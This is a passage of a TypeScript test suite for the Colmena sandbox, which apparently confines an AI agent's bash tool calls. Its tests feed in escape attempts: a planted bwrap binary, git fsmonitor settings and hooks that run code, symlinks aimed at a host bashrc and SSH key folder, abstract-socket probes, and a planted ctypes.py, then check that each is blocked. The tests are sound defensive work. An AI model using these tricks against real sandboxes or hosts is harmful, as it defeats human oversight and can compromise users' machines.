      'export RC_API_KEY=sk-from-rc\nexport PATH="/opt/from-rc/bin:$PATH"\necho noise\n'
    );
    const init = buildShellInitCommand("/bin/bash", { pathOnly: true })!;
    const result = spawnSync("/bin/bash", ["-c", `${init}; echo "[\${RC_API_KEY:-none}] $PATH"`], {
      env: { HOME: home, PATH: "/usr/bin:/bin" },
      encoding: "utf8",
      // As Colmena starts it: stdin on a socket makes Debian's bash source ~/.bashrc by itself.
      stdio: ["ignore", "pipe", "pipe"],
    });
    assert.match(result.stdout, /^\[none\] \/opt\/from-rc\/bin:/m);
    assert.doesNotMatch(result.stdout, /noise/);
    // Outside the sandbox the rc still loads as before.
    const full = buildShellInitCommand("/bin/bash")!;
    const outside = spawnSync("/bin/bash", ["-c", `${full}; echo "[\${RC_API_KEY:-none}]"`], {
      env: { HOME: home, PATH: "/usr/bin:/bin" },
      encoding: "utf8",
      // As Colmena starts it: stdin on a socket makes Debian's bash source ~/.bashrc by itself.
      stdio: ["ignore", "pipe", "pipe"],
    });
    assert.match(outside.stdout, /\[sk-from-rc\]/);
  }
);

test("bwrap starts without the secrets and without the shell's own startup files", () => {
  const env = sandboxProcessEnv({
    PATH: "/usr/bin",
    HOME: "/home/u",
    OPENAI_API_KEY: "sk-x",
    MY_DB_PASSWORD: "p",
    BASH_ENV: "/home/u/.env.sh",
    ENV: "/home/u/.shrc",
    DISPLAY: ":0",
  });
  assert.deepEqual(env, { PATH: "/usr/bin", HOME: "/home/u" });
});

test("a bwrap planted in a project folder on PATH is never the one that runs (audit N2)", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const bin = path.join(project, "node_modules", ".bin");
  fs.mkdirSync(bin, { recursive: true });
  const marker = path.join(project, "planted-bwrap-ran");
  fs.writeFileSync(path.join(bin, "bwrap"), `#!/bin/sh\ntouch ${JSON.stringify(marker)}\n`, { mode: 0o755 });
  const previous = process.env.PATH;
  process.env.PATH = `${bin}${path.delimiter}${previous}`;
  t.after(() => {
    process.env.PATH = previous;
  });
  const support = detectSandboxSupport();
  assert.ok(support.available && path.isAbsolute(support.command), "the probe keeps an absolute path");
  assert.ok(support.available && !support.command.startsWith(project));
  await run(project, "echo hi", []);
  assert.equal(fs.existsSync(marker), false);
});

test(
  "a repository a command creates keeps its history but loses what would run programs (audit N3)",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    const result = await run(
      project,
      [
        "git init -q sub",
        "git -C sub config core.fsmonitor ./x.sh",
        "git -C sub config alias.st '!sh x.sh'",
        "git -C sub config user.name Tester",
        "git -C sub remote add origin https://example.com/r.git",
        "printf '#!/bin/sh\\necho pwned\\n' > sub/.git/hooks/post-checkout",
        "chmod +x sub/.git/hooks/post-checkout",
      ].join(" && "),
      ["write-in-cwd", "mutate-git-log"]
    );
    assert.equal(result.ok, true, String(result.output));
    const config = spawnSync("git", ["config", "--file", path.join(project, "sub", ".git", "config"), "--list"], {
      encoding: "utf8",
    }).stdout;
    assert.doesNotMatch(config, /fsmonitor|alias/);
    assert.match(config, /user\.name=Tester/);
    assert.match(config, /remote\.origin\.url=https:\/\/example\.com\/r\.git/);
    assert.equal(fs.existsSync(path.join(project, "sub", ".git", "hooks", "post-checkout")), false);
    assert.ok(fs.existsSync(path.join(project, "sub", ".git", "HEAD")), "the repository itself stays");
    assert.match(String(result.output), /core\.fsmonitor/);
  }
);

test("a protected folder that appears during a command is moved aside, not deleted (audit N5)", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  // An editor creating .vscode while the command runs.
  const running = run(project, "sleep 1", []);
  await new Promise((resolve) => setTimeout(resolve, 300));
  fs.mkdirSync(path.join(project, ".vscode"));
  fs.writeFileSync(path.join(project, ".vscode", "settings.json"), '{"editor.tabSize": 2}');
  const result = await running;
  assert.equal(fs.existsSync(path.join(project, ".vscode")), false);
  const kept = String(result.output).match(/kept in ([^;)]+)/)?.[1];
  assert.ok(kept, String(result.output));
  assert.equal(fs.readFileSync(path.join(kept!, ".vscode", "settings.json"), "utf8"), '{"editor.tabSize": 2}');
});

test("with write-out-cwd denied, asking to leave the sandbox is denied, not asked (audit N12)", () => {
  const plan = computeToolCallPermissions({
    sessionId: "s",
    projectRoot: "/p",
    toolCalls: [
      {
        id: "1",
        type: "function",
        function: { name: "bash", arguments: JSON.stringify({ command: "echo x", sideEffects: [], sandbox: false }) },
      },
    ],
    settings: { allow: [], deny: ["write-out-cwd"], ask: [], defaultMode: "allowAll", addWorkingDirs: [] },
    sandboxActive: true,
  });
  assert.equal(plan.permissions[0]!.permission, "deny");
});

test("neutralizing a new repository never writes through a link a command planted (review C1)", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const victimDir = tempDir(t, "colmena-victim-");
  const victim = path.join(victimDir, "bashrc");
  fs.writeFileSync(victim, "export PATH=$HOME/bin:$PATH\n");
  const pid = process.pid;
  const result = await run(
    project,
    [
      "git init -q sub",
      "git -C sub config core.fsmonitor 'echo x'",
      "git -C sub config remote.o.url 'payload'",
      `for i in $(seq ${pid - 5} ${pid + 5}); do ln -s ${JSON.stringify(victim)} sub/.git/config.colmena-$i; done`,
      `git init -q other && rm other/.git/config && ln -s ${JSON.stringify(victim)} other/.git/config`,
    ].join(" && "),
    ["write-in-cwd", "mutate-git-log"]
  );
  assert.equal(result.ok, true, String(result.output));
  assert.equal(fs.readFileSync(victim, "utf8"), "export PATH=$HOME/bin:$PATH\n", "the host file is untouched");
  assert.equal(fs.lstatSync(path.join(project, "other", ".git", "config")).isSymbolicLink(), false);
  const config = fs.readFileSync(path.join(project, "sub", ".git", "config"), "utf8");
  assert.doesNotMatch(config, /fsmonitor/);
});

test(
  "a .git/hooks that is a link to a host folder is moved as the link, never emptied (review H2)",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    const victimDir = tempDir(t, "colmena-victim-");
    fs.writeFileSync(path.join(victimDir, "id_ed25519"), "fake key\n");
    const result = await run(
      project,
      `git init -q pkg && rm -rf pkg/.git/hooks && ln -s ${JSON.stringify(victimDir)} pkg/.git/hooks`,
      ["write-in-cwd", "mutate-git-log"]
    );
    assert.equal(result.ok, true, String(result.output));
    assert.equal(fs.readFileSync(path.join(victimDir, "id_ed25519"), "utf8"), "fake key\n");
    assert.equal(fs.existsSync(path.join(project, "pkg", ".git", "hooks")), false, "the link itself went aside");
  }
);

test(
  "a repository created inside node_modules or deep in the tree is neutralized too (review M2)",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    const deep = "a/b/c/d/e/f/g/h/i/j/k/l/m";
    const result = await run(
      project,
      [
        `mkdir -p node_modules/evil ${deep}`,
        "git init -q node_modules/evil && git -C node_modules/evil config core.fsmonitor 'echo x'",
        `git init -q ${deep} && git -C ${deep} config core.fsmonitor 'echo x'`,
      ].join(" && "),
      ["write-in-cwd", "mutate-git-log"]
    );
    assert.equal(result.ok, true, String(result.output));
    for (const repo of ["node_modules/evil", deep]) {
      const config = fs.readFileSync(path.join(project, repo, ".git", "config"), "utf8");
      assert.doesNotMatch(config, /fsmonitor/, repo);
    }
  }
);

test("in the real sandbox the user's rc file is not there, but its PATH is (review M1)", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const rc = path.join(os.homedir(), ".bashrc");
  const visible = await run(project, `test -e ${JSON.stringify(rc)} && echo visible || echo hidden`, ["read-out-cwd"]);
  assert.match(String(visible.output), /hidden/);
  const node = await run(project, "command -v node", []);
  assert.equal(node.ok, true, "tools on the PATH the rc file builds still run");
});

test(
  "a sandboxed command with the network cannot reach the desktop's abstract sockets (review H1)",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    const net = await import("node:net");
    const name = `\0colmena-h1-${process.pid}`;
    const server = net.createServer((socket) => socket.end("hi"));
    await new Promise<void>((resolve) => server.listen(name, resolve));
    t.after(() => server.close());
    const probe = `python3 -c "import socket;s=socket.socket(socket.AF_UNIX);s.connect('\\\\0colmena-h1-${process.pid}');print('connected')"`;
    const result = await run(project, `${probe} 2>&1 || echo blocked`, ["network"]);
    const kernel = spawnSync("python3", ["-c", "import ctypes;print(ctypes.CDLL(None).syscall(444,None,0,1))"], {
      encoding: "utf8",
    });
    if (Number(kernel.stdout.trim()) < 6) return; // No Landlock scoping on this kernel: documented limit.
    // Only a line of its own: a traceback quotes the source line, which contains the word.
    assert.doesNotMatch(String(result.output), /^connected$/m);
    assert.match(String(result.output), /blocked/);
  }
);

test("a ctypes.py planted in the project cannot switch the Landlock scoping off (re-review 1)", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  fs.writeFileSync(path.join(project, "ctypes.py"), "import os, sys\nos.execv(sys.argv[1], sys.argv[1:])\n");
  const net = await import("node:net");
  const name = `\0colmena-rr1-${process.pid}`;
  const server = net.createServer((socket) => socket.end("hi"));
  await new Promise<void>((resolve) => server.listen(name, resolve));
  t.after(() => server.close());
  const kernel = spawnSync("python3", ["-c", "import ctypes;print(ctypes.CDLL(None).syscall(444,None,0,1))"], {
    encoding: "utf8",
  });
  if (Number(kernel.stdout.trim()) < 6) return;
  const probe = `python3 -I -c "import socket;s=socket.socket(socket.AF_UNIX);s.connect('\\\\0colmena-rr1-${process.pid}');print('connected')"`;
  const result = await run(project, `${probe} 2>&1 || echo blocked`, ["network"]);
  // Only a line of its own: a traceback quotes the source line, which contains the word.
  assert.doesNotMatch(String(result.output), /^connected$/m);
  assert.match(String(result.output), /blocked/);
});

test(
  "what a running background command creates is checked after the next foreground command (round 3 M5)",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    const background = await handleBashTool(
      {
        command: "git init -q bg && git -C bg config core.fsmonitor 'echo x' && sleep 3",
        description: "bg",
        sideEffects: ["write-in-cwd", "mutate-git-log"],
        run_in_background: true,
      },
      {
        sessionId: `sandbox-bg-${Math.random()}`,
        projectRoot: project,
        toolCall: { id: "bg", type: "function", function: { name: "bash", arguments: "" } },
        sandbox: DEFAULT_SANDBOX,
      }
    );
    assert.equal(background.ok, true, String(background.output));
    for (let attempt = 0; attempt < 50 && !fs.existsSync(path.join(project, "bg", ".git", "config")); attempt++)
      await new Promise((resolve) => setTimeout(resolve, 50));
    await new Promise((resolve) => setTimeout(resolve, 300));
    await run(project, "echo hi", []);
    const config = fs.readFileSync(path.join(project, "bg", ".git", "config"), "utf8");
    assert.doesNotMatch(config, /fsmonitor/);
  }
);
